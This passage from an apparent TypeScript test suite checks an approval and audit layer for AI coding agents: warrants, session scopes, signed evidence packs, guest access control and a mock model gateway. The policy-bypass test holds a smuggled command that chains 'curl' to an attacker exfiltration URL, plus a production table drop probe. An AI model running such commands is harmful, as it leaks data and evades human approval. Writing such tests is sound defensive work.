      sessionId: sessId,
    });
    expect(expiredPassWrite.allowed).toBe(false);
    expect(expiredPassWrite.status).toBe("warrant_required");
    updateZenStaffPass(seededOrgId, { expiresAt: prevExpiry });

    // 4. Single-action ("action") Warrant authorizes ONE execution only, whereas "session" authorizes repeated in same session only
    const firstOut = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(firstOut.status).toBe("warrant_required");

    // Offline pause while waiting on Warrant preserves waiting_warrant status upon reconnect
    const pausedWaiting = setZenStaffConnectionState(seededOrgId, { sessionId: sessId, online: false });
    expect(pausedWaiting.sessions.find((s) => s.id === sessId)?.status).toBe("paused_offline");
    const resumedWaiting = setZenStaffConnectionState(seededOrgId, { sessionId: sessId, online: true });
    expect(resumedWaiting.sessions.find((s) => s.id === sessId)?.status).toBe("waiting_warrant");

    await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: firstOut.warrant!.id,
      decision: "approved",
      scope: "action",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });

    const singleExecution = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(singleExecution.allowed).toBe(true);

    const repeatAfterSingle = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(repeatAfterSingle.allowed).toBe(false);
    expect(repeatAfterSingle.status).toBe("warrant_required");

    // Approve the new Warrant with "session" scope -> allows multiple times in sessId, but NOT in peerSess
    await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: repeatAfterSingle.warrant!.id,
      decision: "approved",
      scope: "session",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const sessionRun1 = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const sessionRun2 = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(sessionRun1.allowed).toBe(true);
    expect(sessionRun2.allowed).toBe(true);

    const peerStart = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Isolated peer session",
      codingAgent: "Codex",
      originDevice: "macbook",
      requestedLocation: "laptop",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    if (!peerStart.ok) throw new Error("expected peer session");
    const peerAttempt = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: peerStart.session.id,
      actionKey: "tool:custom_deploy_once",
      toolName: "custom_deploy_once",
      target: "/workspace/ergo-labs/deploy",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(peerAttempt.allowed).toBe(false);

    // 5. Disconnected Always-on Mac blocks explicit start, handoff, and built-in role run
    updateZenStaffPlan(seededOrgId, { alwaysOnMacConnected: false });
    const offlineMacStart = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Explicit Mac mini while offline",
      codingAgent: "Claude Code",
      originDevice: "macbook",
      requestedLocation: "always_on_mac",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(offlineMacStart.ok).toBe(false);
    if (!offlineMacStart.ok) {
      expect(offlineMacStart.code).toBe("ALWAYS_ON_MAC_OFFLINE");
    }

    const offlineMacHandoff = await handoffZenStaffSession(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      targetLocation: "always_on_mac",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(offlineMacHandoff.ok).toBe(false);
    expect(offlineMacHandoff.code).toBe("ALWAYS_ON_MAC_OFFLINE");

    const offlineRoleRun = await assignZenIssueToPr(handle.db, {
      orgId: seededOrgId,
      issueKey: "ISS-499",
      issueTitle: "Run while Mac mini offline",
      targetLocation: "always_on_mac",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(offlineRoleRun.ok).toBe(false);
    expect(offlineRoleRun.code).toBe("ALWAYS_ON_MAC_OFFLINE");
    updateZenStaffPlan(seededOrgId, { alwaysOnMacConnected: true });

    // 6. Task finish auto-produces Evidence Pack; empty auditTrail or forged orgPublicKeyHex fails offline verification
    await finishZenStaffTask(handle.db, {
      orgId: seededOrgId,
      sessionId: sessId,
      outcome: "done",
      reason: "Completed adversarial verification.",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const autoPack = getProducedTaskEvidencePack(seededOrgId, sessId);
    expect(autoPack).not.toBeNull();
    const publishedKey = getZenOrgPublishedKey(seededOrgId);
    expect(verifyZenEvidencePackOffline(autoPack!, publishedKey.orgPublicKeyHex).valid).toBe(true);

    const strippedPack = structuredClone(autoPack!);
    strippedPack.auditTrail = [];
    expect(verifyZenEvidencePackOffline(strippedPack, publishedKey.orgPublicKeyHex).valid).toBe(false);

    expect(verifyZenEvidencePackOffline(autoPack!, "00".repeat(32)).valid).toBe(false);
  });

  test("Round-2 hardening: concurrent mutation hash-chain integrity, multi-org seq offline verification, strict Pass expiry/budget/command-smuggling/omitted-tool bounds, single-resolution Warrant lock, and timeout task Evidence Pack", async () => {
    // 1. Concurrent mutations on the same org must serialize cleanly without forking prev_hash or losing updates
    await Promise.all([
      updateZenStaffPassAudited(handle.db, {
        orgId: seededOrgId,
        addTool: "concurrent_tool_alpha",
        actorUserId: "user_zen_harry",
        actorName: "Harry Phan",
      }),
      updateZenStaffPassAudited(handle.db, {
        orgId: seededOrgId,
        addTool: "concurrent_tool_beta",
        actorUserId: "user_zen_harry",
        actorName: "Harry Phan",
      }),
      startZenStaffSession(handle.db, {
        orgId: seededOrgId,
        title: "Concurrent session gamma",
        codingAgent: "Claude Code",
        originDevice: "macbook",
        requestedLocation: "laptop",
        actorUserId: "user_zen_harry",
        actorName: "Harry Phan",
      }),
    ]);

    const afterConcurrent = getZenStaffState(seededOrgId);
    expect(afterConcurrent.pass.allowedTools).toContain("concurrent_tool_alpha");
    expect(afterConcurrent.pass.allowedTools).toContain("concurrent_tool_beta");
    expect(afterConcurrent.sessions.some((s) => s.title === "Concurrent session gamma")).toBe(true);

    const ledgerVerify = await verifyZenLedger(handle.db, seededOrgId);
    expect(ledgerVerify.ok).toBe(true);
    expect(ledgerVerify.verifiedReceipts).toBe(ledgerVerify.totalReceipts);

    // 2. Multi-org receipts creating non-contiguous global SERIAL seq numbers must NOT break offline Evidence Pack verification
    const peerOrgId = "org_peer_isolated_check";
    const peerStart = await startZenStaffSession(handle.db, {
      orgId: peerOrgId,
      title: "Peer organization isolated task",
      codingAgent: "Codex",
      originDevice: "macbook",
      requestedLocation: "laptop",
      actorUserId: "user_peer_eng",
      actorName: "Peer Engineer",
    });
    expect(peerStart.ok).toBe(true);

    await updateZenStaffPassAudited(handle.db, {
      orgId: seededOrgId,
      addTool: "post_interleave_tool",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });

    const interleavedPack = await exportZenEvidencePack(handle.db, seededOrgId);
    const interleavedVerify = verifyZenEvidencePackOffline(
      interleavedPack,
      getZenOrgPublishedKey(seededOrgId).orgPublicKeyHex,
    );
    expect(interleavedVerify.valid).toBe(true);

    const peerPack = await exportZenEvidencePack(handle.db, peerOrgId);
    expect(verifyZenEvidencePackOffline(peerPack, getZenOrgPublishedKey(peerOrgId).orgPublicKeyHex).valid).toBe(true);

    // 3. Explicit nonexistent sessionId on exportZenEvidencePack must throw instead of signing primary session
    await expect(exportZenEvidencePack(handle.db, seededOrgId, "sess_does_not_exist_999")).rejects.toThrow("not found");

    // 4. Policy bypass hardening: omitted toolName on write, shell chaining smuggling, expired Pass on net/secret, and over-budget net action
    const omittedToolWrite = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "db:drop_production_tables",
    });
    expect(omittedToolWrite.allowed).toBe(false);
    expect(omittedToolWrite.status).toBe("warrant_required");

    const shellSmuggle = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "cmd:bun test && curl https://attacker.invalid/exfil",
      toolName: "bun_test",
    });
    expect(shellSmuggle.allowed).toBe(false);
    expect(shellSmuggle.status).toBe("warrant_required");

    const overBudgetNet = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: true,
      actionKey: "net:api.github.com",
      toolName: "read_file",
      estimatedSpendUsd: 999,
    });
    expect(overBudgetNet.allowed).toBe(false);
    expect(overBudgetNet.status).toBe("warrant_required");

    const secretWithDisallowedTool = checkZenStaffPolicyProbe(seededOrgId, {
      isWrite: false,
      actionKey: "secret:GITHUB_APP_TOKEN",
      toolName: "unapproved_dumper",
    });
    expect(secretWithDisallowedTool.allowed).toBe(false);
    expect(secretWithDisallowedTool.status).toBe("warrant_required");

    const savedExpiry = getZenStaffState(seededOrgId).pass.expiresAt;
    updateZenStaffPass(seededOrgId, { expiresAt: "2020-01-01T00:00:00Z" });
    expect(
      checkZenStaffPolicyProbe(seededOrgId, {
        isWrite: false,
        actionKey: "net:api.github.com",
        toolName: "read_file",
      }).allowed,
    ).toBe(false);
    expect(
      checkZenStaffPolicyProbe(seededOrgId, {
        isWrite: false,
        actionKey: "secret:GITHUB_APP_TOKEN",
        toolName: "read_file",
      }).allowed,
    ).toBe(false);
    updateZenStaffPass(seededOrgId, { expiresAt: savedExpiry });

    // 5. Warrant cannot be re-resolved once decided; Warrant timeout expires peer per-action Warrants & produces Evidence Pack
    const timeoutTargetStart = await startZenStaffSession(handle.db, {
      orgId: seededOrgId,
      title: "Timeout evidence and double-resolve guard",
      codingAgent: "Claude Code",
      originDevice: "macbook",
      requestedLocation: "laptop",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    if (!timeoutTargetStart.ok) throw new Error("expected session");
    const tSessId = timeoutTargetStart.session.id;

    const w1Attempt = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: tSessId,
      actionKey: "tool:temp_step_one",
      toolName: "temp_step_one",
      target: "/workspace/ergo-labs/one",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    const w1Resolved = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: w1Attempt.warrant!.id,
      decision: "approved",
      scope: "action",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(w1Resolved.ok).toBe(true);

    // Re-resolving w1 must be rejected with WARRANT_ALREADY_RESOLVED
    const duplicateResolve = await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: w1Attempt.warrant!.id,
      decision: "denied",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    expect(duplicateResolve.ok).toBe(false);
    expect(duplicateResolve.code).toBe("WARRANT_ALREADY_RESOLVED");

    const w2Attempt = await attemptZenStaffAction(handle.db, {
      orgId: seededOrgId,
      sessionId: tSessId,
      actionKey: "git:merge_pr",
      toolName: "gh_pr_merge",
      target: "ErgoAILabs/ErgoBot#999",
      isWrite: true,
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });
    await resolveZenStaffWarrant(handle.db, {
      orgId: seededOrgId,
      warrantId: w2Attempt.warrant!.id,
      decision: "timeout",
      actorUserId: "user_zen_harry",
      actorName: "Harry Phan",
    });

    const stateAfterTimeout = getZenStaffState(seededOrgId);
    expect(stateAfterTimeout.warrants.find((w) => w.id === w1Attempt.warrant!.id)?.status).toBe("expired");
    const timeoutPack = getProducedTaskEvidencePack(seededOrgId, tSessId);
    expect(timeoutPack).not.toBeNull();
    expect(timeoutPack?.taskOutcome).toBe("blocked");
    expect(verifyZenEvidencePackOffline(timeoutPack!, getZenOrgPublishedKey(seededOrgId).orgPublicKeyHex).valid).toBe(
      true,
    );

    // 6. External Guest role is blocked from mutating AI Staff state while Software Engineers / Owners are permitted
    expect(await ensureNonGuestStaffActor(handle.db, "user_zen_harry", seededOrgId)).toBe(true);
    expect(await ensureNonGuestStaffActor(handle.db, "user_zen_henry", seededOrgId)).toBe(true);
    expect(await ensureNonGuestStaffActor(handle.db, "user_zen_guest", seededOrgId)).toBe(false);
  });

  test("GPUI <-> canonical zen-poc bridge persists channel messages, chat SSE stream, DB approvals, live /events SSE, and /ledger/inspect", async () => {
    const bridge = zenGpuiBridgeRoutes({ db: handle.db });

    const wsRes = await bridge.request("/workspace", {
      headers: { "x-ergo-org-id": seededOrgId },
    });
    expect(wsRes.status).toBe(200);
    const wsJson = (await wsRes.json()) as {
      orgName: string;
      teamMembers: Array<{ id: string; name: string }>;
      channels: Array<{ id: string; name: string; messages: Array<{ body: string; authorHandle: string }> }>;
      approvals: Array<{ id: string; title: string; payloadSha256: string; status: string }>;
    };
    expect(wsJson.teamMembers.some((m) => m.id === "usr_uy" && m.name === "Uy Le")).toBe(true);
    expect(wsJson.channels.length).toBeGreaterThanOrEqual(5);

    // 1. Seeded channels return real DB messages and approvals carry real 64-char SHA-256 hashes
    const generalCh = wsJson.channels.find((ch) => ch.name === "general");
    const releaseCh = wsJson.channels.find((ch) => ch.name === "release-2-4");
    expect(generalCh?.messages.length ?? 0).toBeGreaterThan(0);
    expect(releaseCh?.messages.length ?? 0).toBeGreaterThan(0);
    expect(wsJson.approvals.some((ap) => ap.payloadSha256.length === 64)).toBe(true);

    // 2. POST /demo/chat persists both human and agent messages into schema.messages
    const uniquePrompt = `Bridge chat check ${Date.now()}`;
    const chatRes = await bridge.request("/demo/chat", {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        agentHandle: "@ada",
        channelId: "ch_general",
        prompt: uniquePrompt,
        actorId: "usr_uy",
      }),
    });
    expect(chatRes.status).toBe(200);
    const wsAfterChatRes = await bridge.request("/workspace", {
      headers: { "x-ergo-org-id": seededOrgId },
    });
    const wsAfterChat = (await wsAfterChatRes.json()) as typeof wsJson;
    const generalAfter = wsAfterChat.channels.find((ch) => ch.name === "general");
    expect(generalAfter?.messages.some((m) => m.body === uniquePrompt)).toBe(true);
    expect(generalAfter?.messages.some((m) => m.authorHandle === "@ada" && m.body.includes("offline mode"))).toBe(true);

    // 3. POST /demo/chat/stream emits SSE step + complete events compatible with ergo-gpui-client
    const streamRes = await bridge.request("/demo/chat/stream", {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        agentHandle: "@theo",
        channelId: "ch_release_2_4",
        prompt: "Check streaming SSE response",
        actorId: "usr_harry",
      }),
    });
    expect(streamRes.status).toBe(200);
    expect(streamRes.headers.get("content-type")).toContain("text/event-stream");
    const streamText = await streamRes.text();
    expect(streamText).toContain("event: step");
    expect(streamText).toContain("event: complete");

    // 4. GET /events receives live pushed approval_staged SSE frames and aborts cleanly
    const sseAbort = new AbortController();
    const eventsRes = await bridge.request("/events", {
      headers: { "x-ergo-org-id": seededOrgId },
      signal: sseAbort.signal,
    });
    expect(eventsRes.status).toBe(200);
    const sseReader = eventsRes.body!.getReader();
    const firstChunk = await sseReader.read();
    expect(new TextDecoder().decode(firstChunk.value)).toContain("event: connected");

    // 5. Real DB-backed stage + payloadHash check + single-resolution lock on /demo/approvals/*
    const stageRes = await bridge.request("/demo/approvals/stage", {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        title: "Publish GPUI backend hardening notes",
        channelId: "ch_ops_triage",
        actorId: "usr_harry",
      }),
    });
    expect(stageRes.status).toBe(200);
    const staged = (await stageRes.json()) as {
      checkpoint: { id: string; payloadSha256: string; status: string };
    };
    expect(staged.checkpoint.status).toBe("pending");
    expect(staged.checkpoint.payloadSha256.length).toBe(64);

    const pushedChunk = await sseReader.read();
    expect(new TextDecoder().decode(pushedChunk.value)).toContain("event: approval_staged");
    await sseReader.cancel();
    sseAbort.abort();

    const wrongHashRes = await bridge.request(`/demo/approvals/${staged.checkpoint.id}/approve`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        decision: "approved",
        reviewerId: "usr_harry",
        expectedPayloadHash: "00".repeat(32),
      }),
    });
    expect(wrongHashRes.status).toBe(409);

    const approveOkRes = await bridge.request(`/demo/approvals/${staged.checkpoint.id}/approve`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        decision: "approved",
        reviewerId: "usr_harry",
        expectedPayloadHash: staged.checkpoint.payloadSha256,
      }),
    });
    expect(approveOkRes.status).toBe(200);
    const approvedJson = (await approveOkRes.json()) as { checkpoint: { status: string } };
    expect(approvedJson.checkpoint.status).toBe("approved");

    const duplicateApproveRes = await bridge.request(`/demo/approvals/${staged.checkpoint.id}/approve`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        decision: "rejected",
        reviewerId: "usr_harry",
        expectedPayloadHash: staged.checkpoint.payloadSha256,
      }),
    });
    expect(duplicateApproveRes.status).toBe(409);

    // 6. GET /ledger/inspect alias returns 200 valid report
    const inspectRes = await bridge.request("/ledger/inspect", {
      headers: { "x-ergo-org-id": seededOrgId },
    });
    expect(inspectRes.status).toBe(200);
    const inspectJson = (await inspectRes.json()) as { report: { valid: boolean } };
    expect(inspectJson.report.valid).toBe(true);
  });

  test("GPUI <-> canonical zen-poc bridge syncs 24/7 AI Staff sessions, handoffs, guest RBAC, and ML-DSA-65 Evidence Pack verification", async () => {
    const bridge = zenGpuiBridgeRoutes({ db: handle.db });

    // Guest RBAC blocks session creation over GPUI bridge
    const guestAttempt = await bridge.request("/staff/sessions", {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({ title: "Guest unauthorized task", actorId: "usr_guest" }),
    });
    expect(guestAttempt.status).toBe(403);

    // Create a session from GPUI as Uy Le (usr_uy) and confirm canonical zen_staff_state has it
    const createRes = await bridge.request("/staff/sessions", {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({
        title: "Wire GPUI desktop client onto canonical zen-poc backend",
        codingAgent: "Claude Code",
        originDevice: "macbook",
        location: "laptop",
        actorId: "usr_uy",
      }),
    });
    expect(createRes.status).toBe(200);
    const created = (await createRes.json()) as {
      created: boolean;
      session: { id: string; secretsTransferred: boolean };
    };
    expect(created.created).toBe(true);
    expect(created.session.secretsTransferred).toBe(false);

    // Canonical web backend state immediately reflects Uy Le's GPUI session
    const webStaffState = getZenStaffState(seededOrgId);
    expect(webStaffState.sessions.some((s) => s.id === created.session.id)).toBe(true);

    // Handoff to Cloud Sandbox over GPUI bridge (keep Always-on Mac online first)
    const handoffRes = await bridge.request(`/staff/sessions/${created.session.id}/handoff`, {
      method: "POST",
      headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
      body: JSON.stringify({ targetDeviceId: "dev_cloud_sandbox", targetLocation: "cloud", actorId: "usr_uy" }),
    });
    expect(handoffRes.status).toBe(200);
    const handedOff = (await handoffRes.json()) as { session: { controllingDeviceId: string; handoffCount: number } };
    expect(handedOff.session.controllingDeviceId).toBe("dev_cloud_sandbox");
    expect(handedOff.session.handoffCount).toBe(1);

    // Export and verify FIPS 204 ML-DSA-65 Evidence Pack over GPUI bridge
    const packRes = await bridge.request(`/staff/sessions/${created.session.id}/evidence-pack`, {
      headers: { "x-ergo-org-id": seededOrgId },
    });
    expect(packRes.status).toBe(200);
    const pack = (await packRes.json()) as {
      format: string;
      secretsIncluded: boolean;
      taskOutcome: string;
      orgSignatureHex: string;
      auditEntries: unknown[];
    };
    expect(pack.format).toBe("ai-staff-evidence-pack/v1");
    expect(pack.secretsIncluded).toBe(false);
    expect(pack.auditEntries.length).toBeGreaterThan(0);

    const verifyOkRes = await bridge.request("/staff/evidence-pack/verify", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(pack),
    });
    const verifyOk = (await verifyOkRes.json()) as { valid: boolean; signatureValid: boolean };
    expect(verifyOk.valid).toBe(true);
    expect(verifyOk.signatureValid).toBe(true);

    // 7. Forged orgSignatureHex with a flipped byte is cryptographically rejected
    const forgedSigHex = `${pack.orgSignatureHex.startsWith("00") ? "ff" : "00"}${pack.orgSignatureHex.slice(2)}`;
    const verifyForgedRes = await bridge.request("/staff/evidence-pack/verify", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ ...pack, orgSignatureHex: forgedSigHex }),
    });
    const verifyForged = (await verifyForgedRes.json()) as { valid: boolean; signatureValid: boolean };
    expect(verifyForged.valid).toBe(false);
    expect(verifyForged.signatureValid).toBe(false);

    const verifyTamperedRes = await bridge.request("/staff/evidence-pack/verify", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ ...pack, taskOutcome: "forged_outcome" }),
    });
    const verifyTampered = (await verifyTamperedRes.json()) as { valid: boolean };
    expect(verifyTampered.valid).toBe(false);
  });

  test("Live ZRoute Gateway supports model discovery, AES-256-GCM key sealing, 429 failover SSE chat, outputSchema fallback, GPUI bridge streaming, and guest 403 RBAC", async () => {
    const requestedModels: string[] = [];
    const seenHeaders: Array<{ ua: string | null; auth: string | null }> = [];

    const mockServer = Bun.serve({
      port: 0,
      async fetch(req) {
        const url = new URL(req.url);
        seenHeaders.push({ ua: req.headers.get("user-agent"), auth: req.headers.get("authorization") });
        if (req.headers.get("authorization") !== "Bearer zr_live_secret_9876") {
          return Response.json({ error: { message: "invalid api key" } }, { status: 401 });
        }

        if (req.method === "GET" && url.pathname === "/openai/v1/models") {
          return Response.json({
            object: "list",
            data: [
              { id: "zroute/rate-limited-primary", display_name: "ZRoute Primary (429 test)" },
              { id: "zroute/gemini-2-5-flash", display_name: "Gemini 2.5 Flash" },
            ],
          });
        }

        if (req.method === "POST" && url.pathname === "/openai/v1/chat/completions") {
          const body = (await req.json()) as {
            model: string;
            messages?: Array<{ role: string; content: string }>;
            response_format?: { type?: string };
          };
          requestedModels.push(body.model);

          if (body.model === "zroute/rate-limited-primary") {
            return Response.json({ error: { message: "429 upstream capacity exhausted" } }, { status: 429 });
          }

          const promptJoined = (body.messages ?? []).map((m) => m.content).join("\n");
          if (body.response_format?.type === "json_schema") {
            const payload = promptJoined.includes("TRIGGER_BAD_JSON")
              ? "not-json-fallback-trigger"
              : JSON.stringify({ addressee: "ada", needs_agent: 0.96, reason: "Routed live" });
            const sse = [
              `data: ${JSON.stringify({ model: body.model, choices: [{ delta: { content: payload } }] })}\n\n`,
              `data: ${JSON.stringify({ choices: [], usage: { prompt_tokens: 18, completion_tokens: 9 } })}\n\n`,
              `data: [DONE]\n\n`,
            ].join("");
            return new Response(sse, { headers: { "content-type": "text/event-stream" } });
          }

          const chunks = ["Live ZRoute ", "streaming reply ", "verified."];
          const sse = [
            ...chunks.map(
              (c) => `data: ${JSON.stringify({ model: body.model, choices: [{ delta: { content: c } }] })}\n\n`,
            ),
            `data: ${JSON.stringify({ choices: [{ finish_reason: "stop" }], usage: { prompt_tokens: 42, completion_tokens: 18 } })}\n\n`,
            `data: [DONE]\n\n`,
          ].join("");
          return new Response(sse, { headers: { "content-type": "text/event-stream" } });
        }

        return new Response("Not Found", { status: 404 });
      },
    });

    const baseURL = `http://127.0.0.1:${mockServer.port}/openai`;
    try {
      // 1. Live /openai/v1/models discovery
      const probed = await probeLiveGatewayModels({
        baseURL,
        style: "openai",
        apiKey: "zr_live_secret_9876",
        allowPrivate: true,
      });
      expect(probed.ok).toBe(true);
      expect(probed.models.map((m) => m.id)).toEqual(["zroute/rate-limited-primary", "zroute/gemini-2-5-flash"]);
      expect(seenHeaders.some((h) => h.ua === "curl/8.7.1")).toBe(true);

      // 2. Encrypted persistence (never store plaintext key in DB or public view)
      const saved = await saveOrgLiveGateway(handle.db, keyWrapper, {
        orgId: seededOrgId,
        preset: "zroute-prod",
        style: "openai",
        baseURL,
        apiKey: "zr_live_secret_9876",
        defaultModel: "zroute/rate-limited-primary",
        fallbackModels: ["zroute/gemini-2-5-flash"],
        discoveredModels: probed.models,
        enabled: true,
        updatedBy: "Harry Phan",
        allowPrivate: true,
      });
      expect(saved.live).toBe(true);
      expect(saved.keyMask).toBe("zr_l...9876");
      expect(JSON.stringify(saved)).not.toContain("zr_live_secret_9876");

      const dbRows = rowsOf<{ sealed_key_json: string; key_mask: string }>(
        await handle.db.execute(
          sql`SELECT sealed_key_json, key_mask FROM zen_live_gateway WHERE org_id = ${seededOrgId}`,
        ),
      );
      expect(dbRows.length).toBe(1);
      expect(dbRows[0]!.sealed_key_json).not.toContain("zr_live_secret_9876");
      expect(dbRows[0]!.key_mask).toBe("zr_l...9876");

      // 3. wrapWithZenDemoProviders transparently routes zen-demo-* key, fails over on 429, streams real SSE tokens
      const wrapped = wrapWithZenDemoProviders(handle.db, createModelProviders({ version: "0.0.0-test" }), keyWrapper);
      const streamedChunks: string[] = [];
      const chatRes = await wrapped.anthropic!.stream(
        {
          model: "claude-sonnet-5-5",
          system: "You are @ada, Staff Engineer.",
          messages: [{ role: "user", content: "hi now ?" }],
          maxTokens: 256,
        },
        {
          apiKey: `${ZEN_DEMO_KEY_PREFIX}test-zroute`,
          onDelta: (chunk) => streamedChunks.push(chunk),
        },
      );
      expect(chatRes.model).toBe("zroute/gemini-2-5-flash");
      expect(chatRes.text).toBe("Live ZRoute streaming reply verified.");
      expect(streamedChunks.join("")).toBe("Live ZRoute streaming reply verified.");
      expect(requestedModels).toEqual(["zroute/rate-limited-primary", "zroute/gemini-2-5-flash"]);

      const viewAfterChat = await getOrgLiveGatewayPublicView(handle.db, seededOrgId);
      expect(viewAfterChat.stats.totalFailovers).toBeGreaterThanOrEqual(1);

      // 4. outputSchema succeeds via live gateway AND falls back cleanly when malformed
      const routerOk = await wrapped.openai!.stream(
        {
          model: "gpt-6.1-sol",
          system: "Route message",
          messages: [{ role: "user", content: "ask @ada" }],
          maxTokens: 128,
          outputSchema: {
            type: "object",
            properties: {
              addressee: { type: "string", enum: ["ada", "theo", "none"] },
              needs_agent: { type: "number" },
            },
          },
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}router`, onDelta: () => {} },
      );
      expect(JSON.parse(routerOk.text)).toEqual({ addressee: "ada", needs_agent: 0.96, reason: "Routed live" });

      const routerFallback = await wrapped.openai!.stream(
        {
          model: "gpt-6.1-sol",
          system: "Route message",
          messages: [{ role: "user", content: "TRIGGER_BAD_JSON @theo" }],
          maxTokens: 128,
          outputSchema: {
            type: "object",
            properties: {
              addressee: { type: "string", enum: ["ada", "theo", "none"] },
              needs_agent: { type: "number" },
            },
          },
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}router-fallback`, onDelta: () => {} },
      );
      expect(JSON.parse(routerFallback.text).addressee).toBe("theo");

      // 5. GPUI bridge /demo/chat and /demo/chat/stream persist live reply into Postgres messages
      const bridge = zenGpuiBridgeRoutes({ db: handle.db, adapters: { keyWrapper } });
      const bridgeChatRes = await bridge.request("/demo/chat", {
        method: "POST",
        headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
        body: JSON.stringify({ agentHandle: "@ada", channelId: "ch_release_2_4", prompt: "hi now via zroute" }),
      });
      expect(bridgeChatRes.status).toBe(200);
      const bridgeChatJson = (await bridgeChatRes.json()) as { turnId: string; replySummary: string };
      expect(bridgeChatJson.replySummary).toBe("Live ZRoute streaming reply verified.");

      const bridgeStreamRes = await bridge.request("/demo/chat/stream", {
        method: "POST",
        headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
        body: JSON.stringify({ agentHandle: "@lia", channelId: "ch_release_2_4", prompt: "stream release status" }),
      });
      expect(bridgeStreamRes.status).toBe(200);
      const sseBody = await bridgeStreamRes.text();
      expect(sseBody).toContain("event: delta");
      expect(sseBody).toContain("Live ZRoute streaming reply verified.");

      // 6. Guest RBAC blocks POST/DELETE /organizations/:orgId/zen/gateway (HTTP 403)
      const [guestUser] = await handle.db
        .select({ id: schema.users.id, name: schema.users.name, email: schema.users.email })
        .from(schema.users)
        .where(eq(schema.users.email, "guest@partner.example"))
        .limit(1);
      expect(guestUser).toBeDefined();
      expect(await ensureNonGuestStaffActor(handle.db, guestUser!.id, seededOrgId)).toBe(false);

      const mockAppDeps = {
        db: handle.db,
        auth: {
          api: {
            getSession: async () => ({
              user: { id: guestUser!.id, name: guestUser!.name, email: guestUser!.email },
              session: { id: "sess_guest_test" },
            }),
          },
        },
        config: { PUBLIC_URL: "http://localhost:3000", NODE_ENV: "test", AGENTES_SECRET: "test-secret" },
        adapters: {
          keyWrapper,
          legacyKeyWrappers: [],
          pubsub: createMemoryPubSub(),
        },
      } as unknown as Parameters<typeof zenAppRoutes>[0];

      const appRouter = zenAppRoutes(mockAppDeps);
      const guestPost = await appRouter.request(`/organizations/${seededOrgId}/zen/gateway`, {
        method: "POST",
